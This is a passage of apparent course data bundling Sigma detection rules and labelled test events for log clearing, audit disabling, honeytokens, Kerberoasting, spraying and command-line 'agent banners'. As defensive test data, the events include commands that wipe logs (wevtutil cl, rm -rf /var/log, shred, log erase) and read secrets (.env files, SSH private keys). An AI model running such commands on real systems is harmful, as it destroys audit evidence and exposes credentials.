  {"_expect": false, "_note": "Outlook reads a user's photo from a user object", "EventID": 4662, "ObjectServer": "DS", "SubjectUserName": "jsmith", "SubjectDomainName": "CONTOSO", "ObjectType": "%{bf967aba-0de6-11d0-a285-00aa003049e2}", "ObjectName": "%{9a8b7c6d-5e4f-4a3b-8c2d-1e0f9a8b7c6d}", "AccessMask": "0x10", "Properties": "%%7684 {8d3bca50-1d7e-11d0-a081-00aa006c33ed} {bf967aba-0de6-11d0-a285-00aa003049e2}"},
  {"_expect": true, "_note": "An attacker reads the DKM secret with a computer account they control", "EventID": 4662, "ObjectServer": "DS", "SubjectUserName": "WKS042$", "SubjectDomainName": "CONTOSO", "ObjectType": "%{5cb41ed0-0e4c-11d0-a286-00aa003049e2}", "ObjectName": "%{3f6b8a5e-2c1d-4e7f-9a0b-6d5c4e3f2a1b}", "AccessMask": "0x10", "Properties": "%%7684 {8d3bca50-1d7e-11d0-a081-00aa006c33ed} {5cb41ed0-0e4c-11d0-a286-00aa003049e2}"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`hunting-tips`,text:`Hunting tips`},title:`Entra domain federation changed`,rule:`title: Entra domain federation changed
logsource:
  product: azure
  service: auditlogs
detection:
  selection:
    ActivityDisplayName:
      - Set federation settings on domain
      - Set domain authentication
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`kusto`,`splunk`,`esql`,`athena`],events:`[
  {"_expect": true, "_note": "An attacker converts a verified domain to federated with their own IdP", "ActivityDisplayName": "Set domain authentication", "OperationName": "Set domain authentication", "Result": "success", "InitiatedBy": "adm_jdoe@contoso.com", "TargetResources": "contoso-partner.example.com"},
  {"_expect": true, "_note": "An attacker swaps the signing certificate on an existing federation", "ActivityDisplayName": "Set federation settings on domain", "OperationName": "Set federation settings on domain", "Result": "success", "InitiatedBy": "adm_jdoe@contoso.com", "TargetResources": "contoso.com"},
  {"_expect": false, "_note": "An admin adds an unverified domain", "ActivityDisplayName": "Add unverified domain", "OperationName": "Add unverified domain", "Result": "success", "InitiatedBy": "adm_jsmith@contoso.com", "TargetResources": "example.com"}
]
`}],"deeper/agent-banners":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`matching-the-separator`,text:`Matching the separator`},title:`Agent output banners (broken)`,rule:`title: Agent output banners (broken)
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains: '==='
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "agent banner", "User": "www-data", "ParentImage": "/usr/sbin/apache2", "CommandLine": "bash -c \\"echo '===SQL_CTX==='; mysql -N -e 'select user,host from mysql.user'; echo '===END==='\\""},
  {"_expect": true, "_note": "agent task id", "User": "www-data", "ParentImage": "/usr/bin/bash", "CommandLine": "mkdir -p /tmp/i39350_secrets && cp /var/www/.env /tmp/i39350_secrets/"},
  {"_expect": true, "_note": "dash banner", "User": "ubuntu", "ParentImage": "/usr/bin/python3", "CommandLine": "sh -c 'echo ---ENV---; env; echo ---NET---; ip -4 addr'"},
  {"_expect": false, "_note": "CI header", "User": "gitlab-runner", "ParentImage": "/usr/bin/gitlab-runner", "CommandLine": "bash -c 'echo \\"=== Running tests ===\\"; make test'"},
  {"_expect": false, "_note": "CI banner", "User": "gitlab-runner", "ParentImage": "/usr/bin/gitlab-runner", "CommandLine": "bash -c \\"echo '===BUILD==='; make all\\""},
  {"_expect": false, "_note": "merge markers", "User": "deploy", "ParentImage": "/usr/bin/bash", "CommandLine": "grep -rn '=======' src/"},
  {"_expect": false, "_note": "i18n script", "User": "deploy", "ParentImage": "/usr/bin/bash", "CommandLine": "python3 /opt/app/i18n_extract.py --out build/"},
  {"_expect": false, "_note": "plain separator", "User": "deploy", "ParentImage": "/usr/bin/bash", "CommandLine": "awk 'BEGIN{print \\"---\\"}'"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Agent output banners on the command line`,rule:`title: Agent output banners on the command line
id: 6f2c9a41-8d3e-4b7a-9c15-2e4d7a8b9c01
name: agent_output_banner
logsource:
  product: linux
  category: process_creation
detection:
  selection_banner:
    CommandLine|re: 'echo [''"]?(===|---)[A-Z][A-Z0-9_]*(===|---)[''"]? *(;|&&|\\|\\|)'
  selection_task_id:
    CommandLine|re:
      - '(^|[ /"=])i[0-9]{4,7}_?[a-z]+'
      - '(/tmp|/dev/shm)/i[0-9]{4,7}([^0-9A-Za-z]|$)'
  condition: 1 of selection_*
level: medium
---
title: Agent session on one host
correlation:
  type: event_count
  rules:
    - agent_output_banner
  group-by:
    - Computer
  timespan: 10m
  condition:
    gte: 5
level: high
`,pipelines:[],filters:[`title: GitLab runner build banners
logsource:
  product: linux
  category: process_creation
filter:
  rules:
    - 6f2c9a41-8d3e-4b7a-9c15-2e4d7a8b9c01 # Agent output banners on the command line
  selection:
    User: 'gitlab-runner'
    ParentImage: '/usr/bin/gitlab-runner'
  condition: not selection
`],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "agent banner", "User": "www-data", "ParentImage": "/usr/sbin/apache2", "CommandLine": "bash -c \\"echo '===SQL_CTX==='; mysql -N -e 'select user,host from mysql.user'; echo '===END==='\\""},
  {"_expect": true, "_note": "agent task id", "User": "www-data", "ParentImage": "/usr/bin/bash", "CommandLine": "mkdir -p /tmp/i39350_secrets && cp /var/www/.env /tmp/i39350_secrets/"},
  {"_expect": true, "_note": "bare task id", "User": "www-data", "ParentImage": "/usr/bin/bash", "CommandLine": "ls -la /tmp/i21481/"},
  {"_expect": false, "_note": "mkdtemp name", "User": "root", "ParentImage": "/usr/bin/apt-get", "CommandLine": "rm -rf /tmp/apt-dpkg-install-i9939n"},
  {"_expect": true, "_note": "dash banner", "User": "ubuntu", "ParentImage": "/usr/bin/python3", "CommandLine": "sh -c 'echo ---ENV---; env; echo ---NET---; ip -4 addr'"},
  {"_expect": false, "_note": "CI header", "User": "gitlab-runner", "ParentImage": "/usr/bin/gitlab-runner", "CommandLine": "bash -c 'echo \\"=== Running tests ===\\"; make test'"},
  {"_expect": false, "_note": "CI banner", "User": "gitlab-runner", "ParentImage": "/usr/bin/gitlab-runner", "CommandLine": "bash -c \\"echo '===BUILD==='; make all\\""},
  {"_expect": true, "_note": "stolen runner", "User": "gitlab-runner", "ParentImage": "/usr/bin/su", "CommandLine": "bash -c \\"echo '===CREDS==='; cat ~/.ssh/id_ed25519; echo '===END==='\\""},
  {"_expect": false, "_note": "merge markers", "User": "deploy", "ParentImage": "/usr/bin/bash", "CommandLine": "grep -rn '=======' src/"},
  {"_expect": false, "_note": "i18n script", "User": "deploy", "ParentImage": "/usr/bin/bash", "CommandLine": "python3 /opt/app/i18n_extract.py --out build/"},
  {"_expect": false, "_note": "plain separator", "User": "deploy", "ParentImage": "/usr/bin/bash", "CommandLine": "awk 'BEGIN{print \\"---\\"}'"}
]
`,replay:`[
  {"note": "An agent echoes five banners in two minutes", "alert": true, "every": "30s", "events": [
    {"_times": 5, "Computer": "web01.contoso.com", "User": "www-data", "ParentImage": "/usr/sbin/apache2", "CommandLine": "bash -c \\"echo '===STEP_{n}==='; id; echo '===END==='\\""}
  ]},
  {"note": "A build echoes twenty banners from the GitLab runner", "alert": false, "every": "5s", "events": [
    {"_times": 20, "Computer": "web01.contoso.com", "User": "gitlab-runner", "ParentImage": "/usr/bin/gitlab-runner", "CommandLine": "bash -c \\"echo '===BUILD==='; make all\\""}
  ]},
  {"note": "An admin echoes one banner", "alert": false, "every": "1s", "events": [
    {"Computer": "web01.contoso.com", "User": "alice", "ParentImage": "/usr/bin/bash", "CommandLine": "bash -c \\"echo '===DISK==='; df -h\\""}
  ]}
]
`}],"deeper/log-tampering":[{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`the-cleared-log-events`,text:`The cleared-log events`},title:`Security event log cleared`,rule:`title: Security event log cleared
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 1102
    Provider_Name: Microsoft-Windows-Eventlog
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`secops@secops_udm`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker clears the Security log after dumping credentials", "EventID": 1102, "Provider_Name": "Microsoft-Windows-Eventlog", "Channel": "Security", "Computer": "ws01.contoso.com"},
  {"_expect": false, "_note": "A user logs on interactively", "EventID": 4624, "Provider_Name": "Microsoft-Windows-Security-Auditing", "Channel": "Security", "Computer": "ws01.contoso.com"},
  {"_expect": false, "_note": "An administrator changes the audit policy for logon events", "EventID": 4719, "Provider_Name": "Microsoft-Windows-Security-Auditing", "Channel": "Security", "Computer": "ws01.contoso.com"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`the-cleared-log-events`,text:`The cleared-log events`},title:`Event log cleared`,rule:`title: Event log cleared
logsource:
  product: windows
  service: system
detection:
  selection:
    EventID: 104
    Provider_Name: Microsoft-Windows-Eventlog
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`secops@secops_udm`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker clears the PowerShell operational log", "EventID": 104, "Provider_Name": "Microsoft-Windows-Eventlog", "Channel": "Microsoft-Windows-PowerShell/Operational", "Computer": "ws01.contoso.com"},
  {"_expect": true, "_note": "An attacker clears the System log", "EventID": 104, "Provider_Name": "Microsoft-Windows-Eventlog", "Channel": "System", "Computer": "ws01.contoso.com"},
  {"_expect": false, "_note": "The service control manager reports a service start", "EventID": 7036, "Provider_Name": "Service Control Manager", "Channel": "System", "Computer": "ws01.contoso.com"}
]
`},{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`clearing-from-the-command-line`,text:`Clearing from the command line`},title:`Event log cleared or audit policy disabled`,rule:`title: Event log cleared or audit policy disabled
logsource:
  product: windows
  category: process_creation
detection:
  selection_wevtutil:
    Image|endswith: '\\wevtutil.exe'
    CommandLine|contains: 'clear-log'
  selection_powershell:
    CommandLine|contains:
      - 'Clear-EventLog'
      - 'Remove-EventLog'
  selection_auditpol:
    Image|endswith: '\\auditpol.exe'
    CommandLine|contains:
      - 'disable'
      - 'clear'
      - 'remove'
      - 'restore'
  condition: 1 of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker clears the System log with the long wevtutil verb", "Image": "C:\\\\Windows\\\\System32\\\\wevtutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "wevtutil.exe clear-log System"},
  {"_expect": true, "_note": "An attacker clears the Security log with the short wevtutil verb", "Image": "C:\\\\Windows\\\\System32\\\\wevtutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "wevtutil.exe cl Security"},
  {"_expect": true, "_note": "An attacker clears two logs with a PowerShell cmdlet", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "powershell.exe -c \\"Clear-EventLog -LogName Security,System\\""},
  {"_expect": true, "_note": "An attacker turns off success and failure auditing for logons", "Image": "C:\\\\Windows\\\\System32\\\\auditpol.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "auditpol.exe /set /subcategory:\\"Logon\\" /success:disable /failure:disable"},
  {"_expect": false, "_note": "An administrator reads the last five Security events", "Image": "C:\\\\Windows\\\\System32\\\\wevtutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "wevtutil.exe qe Security /c:5 /f:text"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`short-verbs-and-renamed-copies`,text:`Short verbs and renamed copies`},title:`Event log cleared or audit policy disabled`,rule:`title: Event log cleared or audit policy disabled
id: 9d3e5b17-4a2c-4f86-b0e1-2c7a6f8d4e51
logsource:
  product: windows
  category: process_creation
detection:
  selection_wevtutil_img:
    - Image|endswith: '\\wevtutil.exe'
    - OriginalFileName: 'wevtutil.exe'
  selection_wevtutil_cli:
    CommandLine|contains:
      - 'clear-log '
      - ' cl '
  selection_powershell:
    CommandLine|contains:
      - 'Clear-EventLog'
      - 'Remove-EventLog'
  selection_auditpol:
    Image|endswith: '\\auditpol.exe'
    CommandLine|contains:
      - 'disable'
      - 'clear'
      - 'remove'
      - 'restore'
  condition: all of selection_wevtutil_* or selection_powershell or selection_auditpol
level: high
`,pipelines:[],filters:[`title: Contoso image build clears logs
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 9d3e5b17-4a2c-4f86-b0e1-2c7a6f8d4e51 # Event log cleared or audit policy disabled
  selection:
    ParentImage: 'C:\\Program Files\\Contoso\\ImageBuild\\seal.exe'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker clears the System log with the long wevtutil verb", "Image": "C:\\\\Windows\\\\System32\\\\wevtutil.exe", "OriginalFileName": "wevtutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "wevtutil.exe clear-log System"},
  {"_expect": true, "_note": "An attacker clears the Security log with the short wevtutil verb", "Image": "C:\\\\Windows\\\\System32\\\\wevtutil.exe", "OriginalFileName": "wevtutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "wevtutil.exe cl Security"},
  {"_expect": true, "_note": "An attacker clears two logs with a PowerShell cmdlet", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "powershell.exe -c \\"Clear-EventLog -LogName Security,System\\""},
  {"_expect": true, "_note": "An attacker turns off success and failure auditing for logons", "Image": "C:\\\\Windows\\\\System32\\\\auditpol.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "auditpol.exe /set /subcategory:\\"Logon\\" /success:disable /failure:disable"},
  {"_expect": false, "_note": "An administrator reads the last five Security events", "Image": "C:\\\\Windows\\\\System32\\\\wevtutil.exe", "OriginalFileName": "wevtutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "wevtutil.exe qe Security /c:5 /f:text"},
  {"_expect": false, "_note": "The Contoso image build clears the Application log before sealing a golden image", "Image": "C:\\\\Windows\\\\System32\\\\wevtutil.exe", "OriginalFileName": "wevtutil.exe", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\ImageBuild\\\\seal.exe", "CommandLine": "wevtutil.exe cl Application"},
  {"_expect": true, "_note": "An attacker names the image build tool in the command line as a decoy", "Image": "C:\\\\Windows\\\\System32\\\\wevtutil.exe", "OriginalFileName": "wevtutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "wevtutil.exe cl Security /bu:\\"C:\\\\Program Files\\\\Contoso\\\\ImageBuild\\\\seal.exe\\""}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`auditd-configuration-changes`,text:`auditd configuration changes`},title:`Linux audit rules removed or auditing disabled`,rule:`title: Linux audit rules removed or auditing disabled
id: 5b8e2f60-93d7-4c1a-8e45-d07a6c3f1b92
logsource:
  product: linux
  service: auditd
detection:
  selection_rules:
    type: 'CONFIG_CHANGE'
    op: 'remove_rule'
  selection_off:
    type: 'CONFIG_CHANGE'
    audit_enabled: 0
  selection_stopped:
    type: 'DAEMON_END'
  condition: 1 of selection_*
level: high
`,pipelines:[],filters:[`title: Puppet audit rule reloads
logsource:
  product: linux
  service: auditd
filter:
  rules:
    - 5b8e2f60-93d7-4c1a-8e45-d07a6c3f1b92 # Linux audit rules removed or auditing disabled
  selection:
    type: 'CONFIG_CHANGE'
    auid: '4294967295'
    change_id|startswith: 'CHG-'
  condition: not selection
`],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker runs auditctl -D, and the SSH key watch goes with the rest", "type": "CONFIG_CHANGE", "auid": "1003", "ses": "41", "op": "remove_rule", "key": "ssh_keys", "list": "4", "res": "1", "host": "web01.contoso.com"},
  {"_expect": true, "_note": "An attacker runs auditctl -e 0", "type": "CONFIG_CHANGE", "auid": "1003", "ses": "41", "op": "set", "audit_enabled": 0, "old": "1", "res": "1", "host": "web01.contoso.com"},
  {"_expect": true, "_note": "The same auditctl -D on a host locked with -e 2, refused by the kernel", "type": "CONFIG_CHANGE", "auid": "1003", "ses": "41", "op": "remove_rule", "audit_enabled": 2, "res": "0", "host": "db01.contoso.com"},
  {"_expect": true, "_note": "An attacker runs service auditd stop", "type": "DAEMON_END", "op": "terminate", "auid": "1003", "res": "success", "host": "web01.contoso.com"},
  {"_expect": false, "_note": "An administrator adds a watch", "type": "CONFIG_CHANGE", "auid": "1001", "ses": "12", "op": "add_rule", "key": "sshd_config", "list": "4", "res": "1", "host": "web01.contoso.com"},
  {"_expect": false, "_note": "Puppet reloads the audit rules, starting with -D", "type": "CONFIG_CHANGE", "auid": "4294967295", "ses": "4294967295", "op": "remove_rule", "key": "ssh_keys", "list": "4", "res": "1", "host": "web01.contoso.com", "change_id": "CHG-20418"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`journal-rotation-and-deletion`,text:`Journal rotation and deletion`},title:`systemd journal deleted or rotated by hand`,rule:`title: systemd journal deleted or rotated by hand
logsource:
  product: linux
  service: syslog
detection:
  keywords:
    - 'Journal file has been deleted, rotating'
    - 'request to rotate journal, rotating'
  condition: keywords
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`lucene`,`loki`],events:`[
  {"_expect": true, "_note": "An attacker removes the journal files with rm", "host": "web01.contoso.com", "program": "systemd-journald", "message": "/var/log/journal/4f1c2d7ab0e94c6f8d3a5e6b7c809112/system.journal: Journal file has been deleted, rotating."},
  {"_expect": true, "_note": "An attacker rotates the journal and vacuums the archive", "host": "web01.contoso.com", "program": "systemd-journald", "message": "Received client request to rotate journal, rotating."},
  {"_expect": false, "_note": "journald trims its own archive at startup", "host": "web01.contoso.com", "program": "systemd-journald", "message": "Vacuuming done, freed 0B of archived journals from /var/log/journal/4f1c2d7ab0e94c6f8d3a5e6b7c809112."}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`text-logs-under-varlog`,text:`Text logs under /var/log`},title:`Linux log files deleted or journal vacuumed`,rule:`title: Linux log files deleted or journal vacuumed
id: c3a91d74-6e0b-4f25-b8d2-71f5e94a0c68
logsource:
  product: linux
  category: process_creation
detection:
  selection_file_tool:
    Image|endswith:
      - '/rm'
      - '/unlink'
      - '/shred'
      - '/truncate'
  selection_file_path:
    - CommandLine|contains:
        - '/var/log/journal'
        - '/var/log/audit'
        - '/var/log/syslog'
        - '/var/log/messages'
        - '/var/log/auth.log'
        - '/var/log/secure'
        - '/var/log/wtmp'
        - '/var/log/btmp'
        - '/var/log/lastlog'
    - CommandLine|endswith:
        - ' /var/log'
        - ' /var/log/'
  selection_journal:
    Image|endswith: '/journalctl'
    CommandLine|contains: '--vacuum-'
  condition: all of selection_file_* or selection_journal
level: high
`,pipelines:[],filters:[`title: Contoso journal trimming
logsource:
  product: linux
  category: process_creation
filter:
  rules:
    - c3a91d74-6e0b-4f25-b8d2-71f5e94a0c68 # Linux log files deleted or journal vacuumed
  selection:
    CommandLine: 'journalctl --vacuum-size=2G'
  condition: not selection
`],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker empties the login record on a Debian host", "Image": "/usr/bin/truncate", "ParentImage": "/usr/bin/bash", "CommandLine": "truncate -s 0 /var/log/auth.log", "User": "root"},
  {"_expect": true, "_note": "An attacker shreds the same record on a Red Hat host", "Image": "/usr/bin/shred", "ParentImage": "/usr/bin/bash", "CommandLine": "shred -u /var/log/secure /var/log/wtmp", "User": "root"},
  {"_expect": true, "_note": "An attacker deletes the whole directory", "Image": "/usr/bin/rm", "ParentImage": "/usr/bin/bash", "CommandLine": "rm -rf /var/log", "User": "root"},
  {"_expect": true, "_note": "An attacker wipes the journal", "Image": "/usr/bin/journalctl", "ParentImage": "/usr/bin/bash", "CommandLine": "journalctl --rotate --vacuum-time=1s", "User": "root"},
  {"_expect": false, "_note": "The Contoso disk cleanup job trims the journal to 2 GB", "Image": "/usr/bin/journalctl", "ParentImage": "/usr/bin/bash", "CommandLine": "journalctl --vacuum-size=2G", "User": "root"},
  {"_expect": false, "_note": "A package upgrade removes an old application log", "Image": "/usr/bin/rm", "ParentImage": "/usr/bin/dash", "CommandLine": "rm -f /var/log/nginx/access.log.14.gz", "User": "root"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`macos-unified-log`,text:`macOS unified log`},title:`macOS unified log or log files erased`,rule:`title: macOS unified log or log files erased
logsource:
  product: macos
  category: process_creation
detection:
  selection_unified:
    Image|endswith: '/log'
    CommandLine|contains: ' erase'
  selection_file_tool:
    Image|endswith:
      - '/rm'
      - '/srm'
      - '/unlink'
      - '/shred'
      - '/truncate'
  selection_file_path:
    CommandLine|contains:
      - '/var/log'
      - '/var/audit'
      - '/var/db/diagnostics'
      - '/var/db/uuidtext'
  condition: selection_unified or all of selection_file_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker erases the unified log", "Image": "/usr/bin/log", "ParentImage": "/bin/zsh", "CommandLine": "log erase --all", "User": "root"},
  {"_expect": true, "_note": "An attacker deletes the unified log's files by their real path", "Image": "/bin/rm", "ParentImage": "/bin/zsh", "CommandLine": "rm -rf /private/var/db/diagnostics/Persist", "User": "root"},
  {"_expect": true, "_note": "An attacker empties the legacy system log", "Image": "/usr/bin/truncate", "ParentImage": "/bin/zsh", "CommandLine": "truncate -s 0 /var/log/system.log", "User": "root"},
  {"_expect": false, "_note": "A developer reads the last hour of the unified log", "Image": "/usr/bin/log", "ParentImage": "/bin/zsh", "CommandLine": "log show --last 1h --predicate 'process == \\"sshd\\"'", "User": "jdoe"},
  {"_expect": false, "_note": "A developer deletes a build folder", "Image": "/bin/rm", "ParentImage": "/bin/zsh", "CommandLine": "rm -rf /Users/jdoe/src/app/build", "User": "jdoe"}
]
`}],"deeper/honeytokens":[{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],title:`Kerberos activity for a decoy account`,rule:`title: Kerberos activity for a decoy account
id: 7e3a9c51-2f4b-4d8e-a1c6-0b9d5e2f7a13
logsource:
  product: windows
  service: security
detection:
  selection_ticket:
    EventID: 4769
    ServiceName: svc_sqlreport
  selection_logon:
    EventID:
      - 4768
      - 4771
      - 4624
      - 4625
    TargetUserName: svc_sqlreport
  condition: 1 of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`secops@secops_udm`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "roast, RC4", "EventID": 4769, "ServiceName": "svc_sqlreport", "TicketEncryptionType": "0x17", "TicketOptions": "0x40810000", "TargetUserName": "jsmith@CONTOSO.COM", "IpAddress": "::ffff:198.51.100.40"},
  {"_expect": true, "_note": "roast, AES", "EventID": 4769, "ServiceName": "svc_sqlreport", "TicketEncryptionType": "0x12", "TicketOptions": "0x40810000", "TargetUserName": "jsmith@CONTOSO.COM", "IpAddress": "::ffff:198.51.100.40"},
  {"_expect": true, "_note": "password tried", "EventID": 4771, "TargetUserName": "svc_sqlreport", "IpAddress": "::ffff:198.51.100.40"},
  {"_expect": false, "_note": "real SQL service", "EventID": 4769, "ServiceName": "svc_sqlprod", "TicketEncryptionType": "0x12", "TicketOptions": "0x40810000", "TargetUserName": "app01$@CONTOSO.COM", "IpAddress": "::ffff:192.0.2.15"},
  {"_expect": false, "_note": "domain controller", "EventID": 4769, "ServiceName": "DC01$", "TicketEncryptionType": "0x12", "TicketOptions": "0x40810000", "TargetUserName": "jsmith@CONTOSO.COM", "IpAddress": "::ffff:192.0.2.20"}
]
`},{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`compared-with-an-rc4-rule`,text:`Compared with an RC4 rule`},title:`Kerberoasting with RC4 tickets`,rule:`title: Kerberoasting with RC4 tickets
id: 2b7c4e1a-8d3f-4a6b-9e2c-5f1a7d3b8c40
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4769
    TicketEncryptionType: '0x17'
  filter_machine:
    ServiceName|endswith: '$'
  condition: selection and not filter_machine
level: medium
`,pipelines:[],filters:[`title: Legacy services that still use RC4
logsource:
  product: windows
  service: security
filter:
  rules:
    - 2b7c4e1a-8d3f-4a6b-9e2c-5f1a7d3b8c40 # Kerberoasting with RC4 tickets
  selection:
    ServiceName: svc_netapp
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "roast, RC4", "EventID": 4769, "ServiceName": "svc_sqlreport", "TicketEncryptionType": "0x17", "TicketOptions": "0x40810000", "TargetUserName": "jsmith@CONTOSO.COM", "IpAddress": "::ffff:198.51.100.40"},
  {"_expect": true, "_note": "roast, AES", "EventID": 4769, "ServiceName": "svc_sqlreport", "TicketEncryptionType": "0x12", "TicketOptions": "0x40810000", "TargetUserName": "jsmith@CONTOSO.COM", "IpAddress": "::ffff:198.51.100.40"},
  {"_expect": false, "_note": "NetApp filer", "EventID": 4769, "ServiceName": "svc_netapp", "TicketEncryptionType": "0x17", "TicketOptions": "0x40810000", "TargetUserName": "nas01$@CONTOSO.COM", "IpAddress": "::ffff:192.0.2.31"},
  {"_expect": false, "_note": "old HR app", "EventID": 4769, "ServiceName": "svc_hrlegacy", "TicketEncryptionType": "0x17", "TicketOptions": "0x40810000", "TargetUserName": "hr02$@CONTOSO.COM", "IpAddress": "::ffff:192.0.2.44"},
  {"_expect": false, "_note": "machine account", "EventID": 4769, "ServiceName": "WS01$", "TicketEncryptionType": "0x17", "TicketOptions": "0x40810000", "TargetUserName": "jsmith@CONTOSO.COM", "IpAddress": "::ffff:192.0.2.50"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`the-same-idea-elsewhere`,text:`The same idea elsewhere`},title:`Decoy AWS access key used`,rule:`title: Decoy AWS access key used
logsource:
  product: aws
  service: cloudtrail
detection:
  selection:
    userIdentity.accessKeyId: AKIAIOSFODNN7EXAMPLE
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "key tested", "eventSource": "sts.amazonaws.com", "eventName": "GetCallerIdentity", "userIdentity": {"type": "IAMUser", "accessKeyId": "AKIAIOSFODNN7EXAMPLE", "userName": "ci-deploy-legacy"}, "sourceIPAddress": "203.0.113.77"},
  {"_expect": true, "_note": "access denied", "eventSource": "s3.amazonaws.com", "eventName": "ListBuckets", "errorCode": "AccessDenied", "userIdentity": {"type": "IAMUser", "accessKeyId": "AKIAIOSFODNN7EXAMPLE", "userName": "ci-deploy-legacy"}, "sourceIPAddress": "203.0.113.77"},
  {"_expect": false, "_note": "real deploy key", "eventSource": "s3.amazonaws.com", "eventName": "PutObject", "userIdentity": {"type": "IAMUser", "accessKeyId": "AKIAI44QH8DHBEXAMPLE", "userName": "ci-deploy"}, "sourceIPAddress": "192.0.2.10"}
]
`}],"deeper/spraying":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!1,fails:[],section:{id:`the-base-rule`,text:`The base rule`},title:`Failed logon`,rule:`title: Failed logon
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
  condition: selection
level: informational
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`esql@ecs_windows`],events:`[
  {"_expect": true, "_note": "A remote address tries alice with a wrong password", "EventID": 4625, "LogonType": 3, "TargetUserName": "alice", "IpAddress": "203.0.113.5", "SubStatus": "0xc000006a"},
  {"_expect": true, "_note": "The same address tries bob, an account name that does not exist", "EventID": 4625, "LogonType": 3, "TargetUserName": "bob", "IpAddress": "203.0.113.5", "SubStatus": "0xc0000064"},
  {"_expect": false, "_note": "Carol mistypes her password at the console of her own machine", "EventID": 4625, "LogonType": 2, "TargetUserName": "carol", "IpAddress": "127.0.0.1", "SubStatus": "0xc000006a"},
  {"_expect": false, "_note": "A service fails to start as svc_backup with a bad password", "EventID": 4625, "LogonType": 5, "TargetUserName": "svc_backup", "IpAddress": "-", "SubStatus": "0xc000006a"},
  {"_expect": false, "_note": "A local process fails a network logon as dave over IPv6 loopback", "EventID": 4625, "LogonType": 3, "TargetUserName": "dave", "IpAddress": "::1", "SubStatus": "0xc000006a"}
]
